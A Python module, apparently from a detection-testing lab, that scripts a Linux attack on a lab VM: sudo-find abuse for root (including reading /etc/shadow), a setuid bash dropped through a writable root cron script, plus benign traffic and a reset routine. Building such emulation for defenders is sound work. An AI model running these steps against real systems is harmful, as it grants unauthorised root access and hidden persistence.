"""Linux scenario on LNX-APP01: sudo abuse (T1548.003) -> cron persistence (T1053.003).

Foothold: SSH as the low-privilege user `appuser` (target settings: lab/attack_runner/README.md, "LNX-APP01").
1. sudo abuse: `sudo find` is allowed without a password, and find can run a shell as root (GTFOBins).
2. cron: root runs /opt/horusmart/backup.sh every minute and anyone may edit it. The attacker appends a line that
   leaves a setuid copy of bash, waits until root's job has run (up to 3 minutes), then uses it.
Expected logs: auth.log sudo lines, auditd keys exec / cron (watch on backup.sh) / privesc (setuid),
syslog "CRON ... (root) CMD (/opt/horusmart/backup.sh)".
"""

import time

from ..config import LabConfig, check_target
from ..runlog import Run

SCRIPT = "/opt/horusmart/backup.sh"
CLEAN_COPY = "/root/backup.sh.orig"
DROP = "/tmp/.hm-cache"  # noqa: S108  (path on the target VM: the setuid shell the cron payload leaves)


def connect(cfg: LabConfig, password: str, source_ip: str):
    import paramiko

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())  # noqa: S507  (isolated lab VM, new each rebuild)
    sock = None
    if source_ip:
        import socket

        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        sock.bind((source_ip, 0))
        sock.connect((check_target(cfg.linux_ip), 22))
    client.connect(cfg.linux_ip, username=cfg.linux_user, password=password, sock=sock, timeout=10,
                   allow_agent=False, look_for_keys=False)
    return client


def sh(client, command: str, timeout: int = 30) -> str:
    _, out, err = client.exec_command(command, timeout=timeout)  # noqa: S601  (fixed lab commands only)
    text = out.read().decode(errors="replace") + err.read().decode(errors="replace")
    return text.strip()


def as_root(client, command: str) -> str:
    """Run one command as root through the sudo-find misconfiguration."""
    return sh(client, f"sudo -n /usr/bin/find /etc/hostname -exec /bin/sh -c '{command}' \\;")


def run_attack(cfg: LabConfig, run: Run, secrets: dict) -> None:
    client = connect(cfg, secrets["linux_password"], cfg.attack_ip)
    try:
        with run.stage("sudo_abuse", "T1548.003"):
            print("    " + sh(client, "id; sudo -n -l | tail -2"))
            out = as_root(client, "id; head -1 /etc/shadow | cut -d: -f1")
            print(f"    as root: {out}")
            if "uid=0" not in out:
                raise RuntimeError("sudo abuse did not give root")
        with run.stage("cron_persistence", "T1053.003"):
            sh(client, f"echo 'cp /bin/bash {DROP}; chmod 4755 {DROP}' >> {SCRIPT}")
            deadline = time.time() + 180
            while time.time() < deadline:      # the stage ends only after root's job has run (>= 1 cron minute)
                if sh(client, f"test -u {DROP} && echo yes") == "yes":
                    break
                time.sleep(10)
            else:
                raise RuntimeError("root's cron job did not run the payload within 3 minutes")
            print("    " + sh(client, f"{DROP} -p -c id"))
    finally:
        client.close()


def run_benign(cfg: LabConfig, secrets: dict, until: float) -> None:
    """An admin-like day: short SSH sessions with ordinary read-only commands, one every 1-3 minutes."""
    import random

    rng = random.Random()  # noqa: S311  (timing jitter, not security)
    commands = ["uptime", "df -h /", "free -m", "ls -la /opt/horusmart/www", "tail -n 5 /var/log/dpkg.log",
                "systemctl is-active ssh cron", "ps -eo comm --sort=-%cpu | head -5", "cat /etc/os-release"]
    while time.time() < until:
        try:
            client = connect(cfg, secrets["linux_password"], cfg.attack_ip)
            for cmd in rng.sample(commands, 3):
                sh(client, cmd)
                time.sleep(rng.uniform(2, 8))
            client.close()
        except Exception as err:  # noqa: BLE001  (benign traffic must not stop the loop)
            print(f"    benign ssh failed: {err}")
        time.sleep(rng.uniform(60, 180))


def reset(cfg: LabConfig, secrets: dict) -> None:
    """Restore the clean cron script and remove the setuid shell (uses the same sudo-find path as root)."""
    client = connect(cfg, secrets["linux_password"], cfg.attack_ip)
    try:
        as_root(client, f"cp {CLEAN_COPY} {SCRIPT} && chmod 777 {SCRIPT} && rm -f {DROP}")
        left = sh(client, f"grep -c {DROP} {SCRIPT}; test -e {DROP} && echo drop-still-there")
        if left not in ("0",):
            raise RuntimeError(f"reset incomplete: {left}")
    finally:
        client.close()
